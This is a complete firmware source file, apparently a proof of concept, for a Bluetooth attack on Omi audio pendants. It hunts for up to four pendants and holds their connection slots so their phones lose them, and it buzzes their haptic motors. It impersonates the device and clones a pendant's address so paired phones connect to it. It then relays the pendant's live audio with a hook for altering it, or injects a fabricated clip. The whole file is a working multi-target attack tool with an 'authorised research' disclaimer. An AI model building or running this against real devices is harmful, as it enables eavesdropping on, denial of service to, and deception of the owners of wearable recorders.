/*
 * Omi attacker - single-chip multi-role, MULTI-TARGET PoC (XIAO nRF52840, NCS/Zephyr).
 *
 * CENTRAL role (many at once): continuously scan for real Omis (by audio service
 *   UUID) and connect to each one found, up to MAX_TARGETS. Because the pendant is
 *   single-connection, holding its slot forces it off the air to its phone. While
 *   held, buzz each target's haptic continuously (handle discovered per target,
 *   fallback hardcoded). The scanner stays armed, so any pendant that frees up
 *   (phone drops, reboot, comes back in range) is grabbed as soon as it advertises.
 * PERIPHERAL role (many phones): advertise as "Omi" with the Omi audio service from
 *   boot and keep it up, so any phone hunting for its Omi connects to us instead.
 *   When a phone subscribes to audioData, stream a fabricated clip (Opus 16 kHz)
 *   framed exactly like the real device's live audio, to every subscriber at once.
 *
 * Scope note: this out-competes a free/reachable pendant and occupies it; it does
 * NOT forcibly tear down an already-established ENCRYPTED phone<->pendant link (that
 * needs RF jamming, i.e. the separate ButteRFly board). It grabs anything reachable
 * and anything that drops, and wins phones via impersonation.
 *
 * Authorised research on the owner's own devices.
 */
#include <zephyr/kernel.h>
#include <zephyr/device.h>
#include <zephyr/drivers/gpio.h>
#include <zephyr/bluetooth/bluetooth.h>
#include <zephyr/bluetooth/conn.h>
#include <zephyr/bluetooth/uuid.h>
#include <zephyr/bluetooth/gatt.h>
#include <zephyr/logging/log.h>
#include <zephyr/drivers/uart.h>
#include <zephyr/sys/reboot.h>
#include <hal/nrf_power.h>
#include <bluetooth/scan.h>
#include <bluetooth/gatt_dm.h>

#include "victory_audio.h"

LOG_MODULE_REGISTER(bugged_out_takeover, LOG_LEVEL_INF);

/* ---- capacity ---- (CONFIG_BT_MAX_CONN must be >= MAX_TARGETS + MAX_PHONES) */
#define MAX_TARGETS   4     /* real pendants occupied at once */
#define MAX_PHONES    2     /* victim phones on our impostor at once */

/* ---- Omi UUIDs ---- */
#define OMI_AUDIO_SVC_VAL   BT_UUID_128_ENCODE(0x19b10000, 0xe8f2, 0x537e, 0x4f6c, 0xd104768a1214)
#define OMI_AUDIO_DATA_VAL  BT_UUID_128_ENCODE(0x19b10001, 0xe8f2, 0x537e, 0x4f6c, 0xd104768a1214)
#define OMI_AUDIO_CODEC_VAL BT_UUID_128_ENCODE(0x19b10002, 0xe8f2, 0x537e, 0x4f6c, 0xd104768a1214)
static struct bt_uuid_128 omi_audio_svc   = BT_UUID_INIT_128(OMI_AUDIO_SVC_VAL);
static struct bt_uuid_128 omi_audio_data  = BT_UUID_INIT_128(OMI_AUDIO_DATA_VAL);
static struct bt_uuid_128 omi_audio_codec = BT_UUID_INIT_128(OMI_AUDIO_CODEC_VAL);

#define OMI_CODEC_ID        21     /* Opus 16 kHz */
#define OMI_HAPTIC_HANDLE   0x0028 /* fallback haptic value handle (CV1 recon) */

/* MOTOR SAFETY: period between haptic pulses. A single 0x02 per period, never a
 * continuous drive (that would burn out the vibration motor). */
#define BUZZ_PERIOD_MS      5000

/* Haptic service/char, for discovering the buzz handle at runtime rather than
 * trusting the hardcoded fallback (GATT layout varies across fw revisions). */
#define OMI_HAPTIC_SVC_VAL  BT_UUID_128_ENCODE(0xcab1ab95, 0x2ea5, 0x4f4d, 0xbb56, 0x874b72cfc984)
#define OMI_HAPTIC_CHR_VAL  BT_UUID_128_ENCODE(0xcab1ab96, 0x2ea5, 0x4f4d, 0xbb56, 0x874b72cfc984)
static struct bt_uuid_128 omi_haptic_svc = BT_UUID_INIT_128(OMI_HAPTIC_SVC_VAL);
static struct bt_uuid_128 omi_haptic_chr = BT_UUID_INIT_128(OMI_HAPTIC_CHR_VAL);

/* ---- RGB status LED (xiao_ble: led0=red, led1=green, led2=blue, active low) ---- */
static const struct gpio_dt_spec led_r = GPIO_DT_SPEC_GET(DT_ALIAS(led0), gpios);
static const struct gpio_dt_spec led_g = GPIO_DT_SPEC_GET(DT_ALIAS(led1), gpios);
static const struct gpio_dt_spec led_b = GPIO_DT_SPEC_GET(DT_ALIAS(led2), gpios);

static void leds_init(void)
{
	gpio_pin_configure_dt(&led_r, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_g, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_b, GPIO_OUTPUT_INACTIVE);
}
static void led_set(bool r, bool g, bool b)
{
	gpio_pin_set_dt(&led_r, r);
	gpio_pin_set_dt(&led_g, g);
	gpio_pin_set_dt(&led_b, b);
}

/* =====================================================================
 * Connection tracking (many targets, many phones)
 * ===================================================================== */
/* per-target discovery runs as a small state machine: first find + subscribe to
 * the pendant's live audio (so we can relay it = MITM), then find the haptic. */
enum disc_phase {
	DISC_DONE = 0,
	DISC_NEED_AUDIO,   /* discover audio svc + subscribe to live audioData */
	DISC_NEED_HAPTIC,  /* discover haptic char for the buzz handle */
};
struct target {
	struct bt_conn *conn;      /* our central link to a real pendant (we are "the app") */
	uint16_t haptic_handle;    /* resolved per device; starts at fallback */
	enum disc_phase phase;
	struct bt_gatt_subscribe_params sub;  /* subscription to the pendant's live audio */
};
static struct target targets[MAX_TARGETS];
static struct bt_conn *phones[MAX_PHONES];   /* victim phones on our impostor */

/* MITM mode: RELAY the pendant's real audio to the phone (default), vs INJECT the
 * fabricated clip. Relay = "talk to both sides"; the transform hook below is where
 * the live audio could be altered before forwarding. */
static bool inject_mode;   /* false = relay real audio; true = play victory clip */

static int targets_count(void)
{
	int n = 0;
	for (int i = 0; i < MAX_TARGETS; i++) if (targets[i].conn) n++;
	return n;
}
static int phones_count(void)
{
	int n = 0;
	for (int i = 0; i < MAX_PHONES; i++) if (phones[i]) n++;
	return n;
}
static struct target *target_by_conn(struct bt_conn *conn)
{
	for (int i = 0; i < MAX_TARGETS; i++) if (targets[i].conn == conn) return &targets[i];
	return NULL;
}
static struct target *target_alloc(struct bt_conn *conn)
{
	for (int i = 0; i < MAX_TARGETS; i++) {
		if (!targets[i].conn) {
			targets[i].conn = bt_conn_ref(conn);
			targets[i].haptic_handle = OMI_HAPTIC_HANDLE;
			targets[i].phase = DISC_NEED_AUDIO;
			memset(&targets[i].sub, 0, sizeof(targets[i].sub));
			return &targets[i];
		}
	}
	return NULL;
}

/* forward decls */
static void start_impersonation_adv(void);
static void led_update(void);

/* =====================================================================
 * PERIPHERAL side: impersonated Omi audio service, many phones
 * ===================================================================== */
static ssize_t read_codec(struct bt_conn *conn, const struct bt_gatt_attr *attr,
			  void *buf, uint16_t len, uint16_t offset)
{
	uint8_t v = OMI_CODEC_ID;
	LOG_INF("phone read audioCodec -> %d", v);
	return bt_gatt_attr_read(conn, attr, buf, len, offset, &v, sizeof(v));
}

static void audio_ccc_changed(const struct bt_gatt_attr *attr, uint16_t value)
{
	LOG_INF("a phone %s audioData", (value == BT_GATT_CCC_NOTIFY) ? "SUBSCRIBED to"
								       : "unsubscribed from");
	led_update();
}

/* Service layout: [0]=svc [1]=audioData decl [2]=audioData value [3]=CCC
 *                 [4]=audioCodec decl [5]=audioCodec value */
BT_GATT_SERVICE_DEFINE(omi_svc,
	BT_GATT_PRIMARY_SERVICE(&omi_audio_svc),
	BT_GATT_CHARACTERISTIC(&omi_audio_data.uuid, BT_GATT_CHRC_NOTIFY,
			       BT_GATT_PERM_NONE, NULL, NULL, NULL),
	BT_GATT_CCC(audio_ccc_changed, BT_GATT_PERM_READ | BT_GATT_PERM_WRITE),
	BT_GATT_CHARACTERISTIC(&omi_audio_codec.uuid, BT_GATT_CHRC_READ,
			       BT_GATT_PERM_READ, read_codec, NULL, NULL),
);
#define AUDIO_DATA_ATTR (&omi_svc.attrs[2])

static const struct bt_data ad[] = {
	BT_DATA_BYTES(BT_DATA_FLAGS, (BT_LE_AD_GENERAL | BT_LE_AD_NO_BREDR)),
	BT_DATA(BT_DATA_NAME_COMPLETE, "Omi", 3),
	BT_DATA_BYTES(BT_DATA_UUID128_ALL, OMI_AUDIO_SVC_VAL),
};

/* ---- impostor identity ----
 * A phone already paired with the real Omi reconnects to its SAVED address, so to
 * beat it we clone the occupied pendant's address onto a 2nd local identity and
 * advertise with that. Until a clone happens we advertise with our own address,
 * which still wins any phone doing a fresh name/service scan. */
#define IMPOSTOR_ID 1
static uint8_t impostor_id = BT_ID_DEFAULT;   /* becomes IMPOSTOR_ID once cloned */
static bool impostor_cloned;

static void start_impersonation_adv(void)
{
	if (phones_count() >= MAX_PHONES) {
		return; /* no capacity for another phone; leave adv stopped */
	}
	/* fast connectable adv so the phone sees us first; USE_IDENTITY so we
	 * advertise with our (possibly cloned) identity address, not an RPA. */
	struct bt_le_adv_param p = {
		.id = impostor_id,
		.options = BT_LE_ADV_OPT_CONNECTABLE | BT_LE_ADV_OPT_USE_IDENTITY,
		.interval_min = 0x0020, /* 20 ms */
		.interval_max = 0x0030, /* 30 ms */
		.peer = NULL,
	};
	int err = bt_le_adv_start(&p, ad, ARRAY_SIZE(ad), NULL, 0);
	if (err == -EALREADY) {
		return; /* already advertising, fine */
	}
	if (err) {
		LOG_ERR("impersonation adv start failed (%d)", err);
	} else {
		LOG_INF("impersonating 'Omi' (%s address, fast adv)",
			impostor_cloned ? "CLONED pendant" : "own");
	}
}

/* Restart advertising OFF the connection-callback context: a legacy connectable
 * advertiser auto-stops when it yields a connection, and restarting it inline
 * races the teardown (-ENOMEM). A short defer lets the stack settle. */
static void adv_restart_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	start_impersonation_adv();
}
static K_WORK_DELAYABLE_DEFINE(adv_restart_work, adv_restart_handler);
static void schedule_adv_restart(void)
{
	k_work_schedule(&adv_restart_work, K_MSEC(200));
}

/* Clone the occupied pendant's address onto the impostor identity so a phone that
 * is already paired with the real Omi reconnects to US. Done once, for the first
 * pendant occupied (one impostor can only wear one address). */
static void clone_pendant_addr(struct bt_conn *conn)
{
	if (impostor_cloned) {
		return;
	}
	struct bt_conn_info info;
	if (bt_conn_get_info(conn, &info)) {
		return;
	}
	bt_addr_le_t tgt;
	bt_addr_le_copy(&tgt, info.le.dst);
	char s[BT_ADDR_LE_STR_LEN];
	bt_addr_le_to_str(&tgt, s, sizeof(s));

	bt_le_adv_stop();   /* drop the own-address impostor before switching identity */
	int e = bt_id_reset(IMPOSTOR_ID, &tgt, NULL);
	if (e < 0) {
		LOG_WRN("address clone failed (%d); impostor keeps own address", e);
		return;   /* caller restarts adv on whatever id we had */
	}
	impostor_id = IMPOSTOR_ID;
	impostor_cloned = true;
	LOG_INF("CLONED pendant address %s onto impostor identity", s);
}

/* true if at least one connected phone has enabled notifications */
static bool any_phone_subscribed(void)
{
	for (int i = 0; i < MAX_PHONES; i++) {
		if (phones[i] && bt_gatt_is_subscribed(phones[i], AUDIO_DATA_ATTR,
						       BT_GATT_CCC_NOTIFY)) {
			return true;
		}
	}
	return false;
}

/* Stream the fabricated clip to EVERY subscribed phone (bt_gatt_notify(NULL,...)
 * fans out to all subscribers), in Omi framing: [seq_hi, seq_lo, index=0, opus]. */
static void audio_stream_thread(void)
{
	uint16_t seq = 0;
	uint8_t notif[3 + 255];
	while (1) {
		if (!inject_mode || !any_phone_subscribed()) {
			k_sleep(K_MSEC(100));
			continue;   /* relay mode forwards real audio in the notify cb instead */
		}
		led_update(); /* blue while feeding */
		uint32_t blob_off = 0;
		for (uint32_t i = 0; i < VICTORY_FRAME_COUNT; i++) {
			uint8_t flen = victory_frame_len[i];
			if (!any_phone_subscribed()) break;
			notif[0] = seq >> 8; notif[1] = seq & 0xff; notif[2] = 0x00;
			memcpy(&notif[3], &victory_audio_blob[blob_off], flen);
			int err = bt_gatt_notify(NULL, AUDIO_DATA_ATTR, notif, 3 + flen);
			if (err == -ENOMEM) { k_sleep(K_MSEC(5)); i--; continue; } /* retry */
			blob_off += flen;
			seq++;
			k_sleep(K_MSEC(20)); /* 20 ms frames = real-time */
		}
		LOG_INF("delivered victory clip to subscribers (%d frames)", VICTORY_FRAME_COUNT);
		k_sleep(K_MSEC(500));
	}
}
K_THREAD_DEFINE(audio_tid, 2048, audio_stream_thread, NULL, NULL, NULL, 7, 0, 0);

/* =====================================================================
 * CENTRAL side: find + occupy + buzz every reachable pendant
 * ===================================================================== */
static void buzz_work_handler(struct k_work *work);
static K_WORK_DELAYABLE_DEFINE(buzz_work, buzz_work_handler);

static void buzz_work_handler(struct k_work *work)
{
	int held = 0;
	uint8_t v = 0x02;
	for (int i = 0; i < MAX_TARGETS; i++) {
		if (targets[i].conn) {
			held++;
			int err = bt_gatt_write_without_response(targets[i].conn,
								 targets[i].haptic_handle,
								 &v, sizeof(v), false);
			if (err && err != -ENOMEM) {
				LOG_WRN("buzz write to target %d failed (%d)", i, err);
			}
		}
	}
	if (held) {
		/* MOTOR SAFETY: a single short pulse on a long period, NOT continuous
		 * drive. Continuous 0x02 would run the haptic motor non-stop and burn
		 * it out. One nudge every few seconds proves control without damage. */
		k_work_schedule(&buzz_work, K_MSEC(BUZZ_PERIOD_MS));
	}
}

/* ===== MITM relay: forward the pendant's live audio to the phone =====
 * This is the callback for OUR subscription to the REAL pendant's audioData. Each
 * notification from the pendant is forwarded verbatim to every subscribed phone.
 * transform_audio() is the hook where the live stream could be altered. */
static void transform_audio(uint8_t *buf, uint16_t len)
{
	ARG_UNUSED(buf);
	ARG_UNUSED(len);
	/* pass-through for now; alter the opus payload here to change what is heard */
}

static uint8_t relay_notify(struct bt_conn *conn, struct bt_gatt_subscribe_params *params,
			    const void *data, uint16_t length)
{
	if (!data) {
		return BT_GATT_ITER_STOP;   /* pendant removed the subscription */
	}
	if (!inject_mode && length > 0 && any_phone_subscribed()) {
		static uint8_t relay_buf[3 + 255];
		uint16_t n = MIN(length, sizeof(relay_buf));
		memcpy(relay_buf, data, n);
		transform_audio(relay_buf, n);
		bt_gatt_notify(NULL, AUDIO_DATA_ATTR, relay_buf, n);  /* -> all phones */
	}
	return BT_GATT_ITER_CONTINUE;
}

/* ---- per-target discovery, serialised (gatt_dm is one-at-a-time):
 *      phase 1 = audio svc -> subscribe to live audio; phase 2 = haptic handle ---- */
static const struct bt_gatt_dm_cb audio_dm_cb;    /* defined below */
static const struct bt_gatt_dm_cb haptic_dm_cb;   /* defined below */
static bool dm_busy;

static void try_next_discovery(void)
{
	if (dm_busy) return;
	for (int i = 0; i < MAX_TARGETS; i++) {
		struct target *t = &targets[i];
		if (!t->conn || t->phase == DISC_DONE) continue;

		const struct bt_uuid *svc = (t->phase == DISC_NEED_AUDIO)
						? &omi_audio_svc.uuid : &omi_haptic_svc.uuid;
		const struct bt_gatt_dm_cb *cb = (t->phase == DISC_NEED_AUDIO)
						? &audio_dm_cb : &haptic_dm_cb;
		dm_busy = true;
		int err = bt_gatt_dm_start(t->conn, svc, cb, t);
		if (err) {
			LOG_WRN("discovery (%s) start failed (%d)",
				t->phase == DISC_NEED_AUDIO ? "audio" : "haptic", err);
			/* skip this phase and move on so buzz/relay degrade gracefully */
			t->phase = (t->phase == DISC_NEED_AUDIO) ? DISC_NEED_HAPTIC : DISC_DONE;
			dm_busy = false;
			continue;
		}
		return; /* one in flight; the rest wait */
	}
}

/* phase 1: found the audio service -> subscribe to the live audioData notifications */
static void audio_dm_completed(struct bt_gatt_dm *dm, void *ctx)
{
	struct target *t = ctx;
	const struct bt_gatt_dm_attr *chr = bt_gatt_dm_char_by_uuid(dm, &omi_audio_data.uuid);
	const struct bt_gatt_dm_attr *ccc = chr ?
		bt_gatt_dm_desc_by_uuid(dm, chr, BT_UUID_GATT_CCC) : NULL;
	const struct bt_gatt_chrc *c = chr ? bt_gatt_dm_attr_chrc_val(chr) : NULL;
	if (t && c && ccc) {
		t->sub.notify = relay_notify;
		t->sub.value = BT_GATT_CCC_NOTIFY;
		t->sub.value_handle = c->value_handle;
		t->sub.ccc_handle = ccc->handle;
		int err = bt_gatt_subscribe(t->conn, &t->sub);
		if (err && err != -EALREADY) {
			LOG_WRN("subscribe to pendant audio failed (%d)", err);
		} else {
			LOG_INF("MITM: subscribed to the pendant's live audio (relaying)");
		}
	} else {
		LOG_WRN("pendant audioData not found; cannot relay live audio");
	}
	if (t) t->phase = DISC_NEED_HAPTIC;
	bt_gatt_dm_data_release(dm);
	dm_busy = false;
	try_next_discovery();
}
static void audio_dm_failed(struct bt_conn *conn, void *ctx)   /* not-found variant */
{
	struct target *t = ctx;
	if (t) t->phase = DISC_NEED_HAPTIC;
	LOG_WRN("pendant audio service not found; relay unavailable for this target");
	dm_busy = false;
	try_next_discovery();
}
static void audio_dm_error(struct bt_conn *conn, int err, void *ctx)
{
	struct target *t = ctx;
	if (t) t->phase = DISC_NEED_HAPTIC;
	LOG_WRN("audio discovery error %d; relay unavailable for this target", err);
	dm_busy = false;
	try_next_discovery();
}
static const struct bt_gatt_dm_cb audio_dm_cb = {
	.completed = audio_dm_completed,
	.service_not_found = audio_dm_failed,
	.error_found = audio_dm_error,
};

/* phase 2: found the haptic service -> resolve the buzz handle */
static void haptic_dm_completed(struct bt_gatt_dm *dm, void *ctx)
{
	struct target *t = ctx;
	const struct bt_gatt_dm_attr *chr = bt_gatt_dm_char_by_uuid(dm, &omi_haptic_chr.uuid);
	if (t && chr) {
		const struct bt_gatt_chrc *c = bt_gatt_dm_attr_chrc_val(chr);
		if (c) {
			t->haptic_handle = c->value_handle;
			LOG_INF("discovered haptic handle 0x%04x for a target", t->haptic_handle);
		}
	} else {
		LOG_WRN("haptic char absent; keeping fallback handle");
	}
	if (t) t->phase = DISC_DONE;
	bt_gatt_dm_data_release(dm);
	dm_busy = false;
	try_next_discovery();
}
static void haptic_dm_not_found(struct bt_conn *conn, void *ctx)
{
	struct target *t = ctx;
	if (t) t->phase = DISC_DONE;
	LOG_WRN("haptic service not found; using fallback handle");
	dm_busy = false;
	try_next_discovery();
}
static void haptic_dm_error(struct bt_conn *conn, int err, void *ctx)
{
	struct target *t = ctx;
	if (t) t->phase = DISC_DONE;
	LOG_WRN("haptic discovery error %d; using fallback handle", err);
	dm_busy = false;
	try_next_discovery();
}
static const struct bt_gatt_dm_cb haptic_dm_cb = {
	.completed = haptic_dm_completed,
	.service_not_found = haptic_dm_not_found,
	.error_found = haptic_dm_error,
};

/* kick discovery a short while after a connect (let 2M PHY/params settle first,
 * otherwise the first discovery races the negotiation and times out) */
static void disc_work_handler(struct k_work *work)
{
	ARG_UNUSED(work);
	try_next_discovery();
}
static K_WORK_DELAYABLE_DEFINE(disc_work, disc_work_handler);

static void scan_filter_match(struct bt_scan_device_info *device_info,
			      struct bt_scan_filter_match *filter_match, bool connectable)
{
	char addr[BT_ADDR_LE_STR_LEN];
	bt_addr_le_to_str(device_info->recv_info->addr, addr, sizeof(addr));
	LOG_INF("pendant found: %s (rssi %d)", addr, device_info->recv_info->rssi);
}

static void scan_connecting(struct bt_scan_device_info *device_info, struct bt_conn *conn)
{
	LOG_INF("connecting to a pendant (occupying its slot)");
}

BT_SCAN_CB_INIT(scan_cb, scan_filter_match, NULL, NULL, scan_connecting);

/* aggressive, near-continuous active scan: catch a pendant the instant it
 * advertises (e.g. a momentary gap in its browser/app link) and win the race. */
static struct bt_le_scan_param aggressive_scan = {
	.type = BT_LE_SCAN_TYPE_ACTIVE,
	.options = BT_LE_SCAN_OPT_NONE,   /* no duplicate filtering: see every advert */
	.interval = 0x0040,               /* 40 ms */
	.window = 0x0030,                 /* 30 ms (~75% duty; leaves room for adv) */
};
/* tenacious hold: short interval keeps the pendant busy and locked to us */
static struct bt_le_conn_param aggressive_conn = {
	.interval_min = 12,   /* 15 ms */
	.interval_max = 24,   /* 30 ms */
	.latency = 0,
	.timeout = 200,       /* 2 s supervision */
};

static void scan_init(void)
{
	struct bt_scan_init_param param = {
		.scan_param = &aggressive_scan,
		.connect_if_match = true,
		.conn_param = &aggressive_conn,
	};
	bt_scan_init(&param);
	bt_scan_cb_register(&scan_cb);
	bt_scan_filter_add(BT_SCAN_FILTER_TYPE_UUID, &omi_audio_svc.uuid);
	bt_scan_filter_enable(BT_SCAN_UUID_FILTER, false);
}

static void start_hunting(void)
{
	if (targets_count() >= MAX_TARGETS) {
		LOG_INF("at target capacity (%d); not scanning for more", MAX_TARGETS);
		return;
	}
	int err = bt_scan_start(BT_SCAN_TYPE_SCAN_ACTIVE);
	if (err == -EALREADY) {
		return;
	}
	if (err) {
		LOG_ERR("scan start failed (%d)", err);
	} else {
		LOG_INF("hunting for pendants (%d/%d held) ...", targets_count(), MAX_TARGETS);
	}
	led_update();
}

/* =====================================================================
 * LED state: blue if feeding audio, else red if holding, else green (hunting)
 * ===================================================================== */
static void led_update(void)
{
	if (any_phone_subscribed()) {
		led_set(false, false, true);   /* blue = feeding audio */
	} else if (targets_count() > 0) {
		led_set(true, false, false);   /* red = holding + buzzing */
	} else {
		led_set(false, true, false);   /* green = hunting */
	}
}

/* =====================================================================
 * Shared connection callbacks (both roles)
 * ===================================================================== */
static void connected(struct bt_conn *conn, uint8_t err)
{
	struct bt_conn_info info;
	bt_conn_get_info(conn, &info);

	if (err) {
		LOG_WRN("connection failed (%d)", err);
		start_hunting();        /* keep looking */
		schedule_adv_restart();
		return;
	}

	if (info.role == BT_CONN_ROLE_CENTRAL) {
		/* we connected out to a real pendant */
		struct target *t = target_alloc(conn);
		if (!t) {
			LOG_WRN("no target slot free; dropping this pendant");
			bt_conn_disconnect(conn, BT_HCI_ERR_REMOTE_USER_TERM_CONN);
			return;
		}
		LOG_INF("OCCUPIED a pendant (%d/%d held; now off-air to its phone)",
			targets_count(), MAX_TARGETS);
		k_work_schedule(&buzz_work, K_MSEC(1500));  /* settle, then buzz all */
		k_work_schedule(&disc_work, K_MSEC(1600));  /* settle, then discover */
		clone_pendant_addr(conn);   /* wear this pendant's address for the phone */
		start_hunting();            /* keep grabbing more pendants */
		schedule_adv_restart();     /* (re)advertise, now with the cloned address */
		led_update();
	} else {
		/* a phone connected to our impostor */
		for (int i = 0; i < MAX_PHONES; i++) {
			if (!phones[i]) { phones[i] = bt_conn_ref(conn); break; }
		}
		LOG_INF("PHONE connected to our impostor (%d/%d)", phones_count(), MAX_PHONES);
		schedule_adv_restart();     /* restart adv for the next phone (if capacity) */
		led_update();
	}
}

static void disconnected(struct bt_conn *conn, uint8_t reason)
{
	struct target *t = target_by_conn(conn);
	if (t) {
		LOG_INF("lost a pendant (%d); re-hunting", reason);
		bt_conn_unref(t->conn);
		t->conn = NULL;
		t->phase = DISC_DONE;
		memset(&t->sub, 0, sizeof(t->sub));
		start_hunting();
		led_update();
		return;
	}
	for (int i = 0; i < MAX_PHONES; i++) {
		if (phones[i] == conn) {
			LOG_INF("a phone disconnected (%d)", reason);
			bt_conn_unref(phones[i]);
			phones[i] = NULL;
			schedule_adv_restart();     /* re-open a slot for another phone */
			led_update();
			return;
		}
	}
}

BT_CONN_CB_DEFINE(conn_callbacks) = {
	.connected = connected,
	.disconnected = disconnected,
};

/* ===== hands-free reflash: Arduino-style 1200bps-touch =====
 * When a host opens our USB-CDC console at 1200 baud, set the Adafruit UF2
 * bootloader magic in GPREGRET and reboot: the board drops into the UF2
 * bootloader by itself, so the flasher never needs the physical double-tap. */
#define ADAFRUIT_UF2_MAGIC 0x57
static void bootloader_touch_thread(void)
{
	const struct device *cdc = DEVICE_DT_GET(DT_CHOSEN(zephyr_console));
	if (!device_is_ready(cdc)) {
		return;
	}
	while (1) {
		uint32_t baud = 0;
		if (uart_line_ctrl_get(cdc, UART_LINE_CTRL_BAUD_RATE, &baud) == 0 &&
		    baud == 1200) {
			LOG_INF("1200bps touch: rebooting into UF2 bootloader for reflash");
			k_sleep(K_MSEC(50));
			nrf_power_gpregret_set(NRF_POWER, 0, ADAFRUIT_UF2_MAGIC);
			sys_reboot(SYS_REBOOT_COLD);
		}
		/* runtime mode toggle over the console */
		unsigned char c;
		if (uart_poll_in(cdc, &c) == 0) {
			if (c == 'i') { inject_mode = true;  LOG_INF("mode: INJECT victory clip"); }
			else if (c == 'r') { inject_mode = false; LOG_INF("mode: RELAY live audio"); }
		}
		k_sleep(K_MSEC(200));
	}
}
K_THREAD_DEFINE(btldr_tid, 768, bootloader_touch_thread, NULL, NULL, NULL, 7, 0, 0);

int main(void)
{
	int err;

	leds_init();
	led_set(false, false, false);

	err = bt_enable(NULL);
	if (err) {
		LOG_ERR("bt_enable failed (%d)", err);
		return 0;
	}
	LOG_INF("BLE up; multi-target Omi attack (%d targets, %d phones)",
		MAX_TARGETS, MAX_PHONES);

	/* ensure a 2nd identity exists so we can later clone a pendant's address */
	bt_addr_le_t ids[CONFIG_BT_ID_MAX];
	size_t id_count = CONFIG_BT_ID_MAX;
	bt_id_get(ids, &id_count);
	if (id_count < 2) {
		int id = bt_id_create(NULL, NULL);  /* random static addr for now */
		if (id < 0) {
			LOG_WRN("couldn't create impostor identity (%d); clone disabled", id);
		}
	}

	scan_init();
	start_impersonation_adv();  /* impersonate from boot: catch any phone early */
	start_hunting();            /* and hunt for pendants in parallel */

	while (1) {
		k_sleep(K_SECONDS(5));
		LOG_INF("state: held=%d/%d phones=%d/%d feeding=%d haptic0=0x%04x",
			targets_count(), MAX_TARGETS, phones_count(), MAX_PHONES,
			any_phone_subscribed(), targets[0].haptic_handle);
		led_update();
	}
	return 0;
}
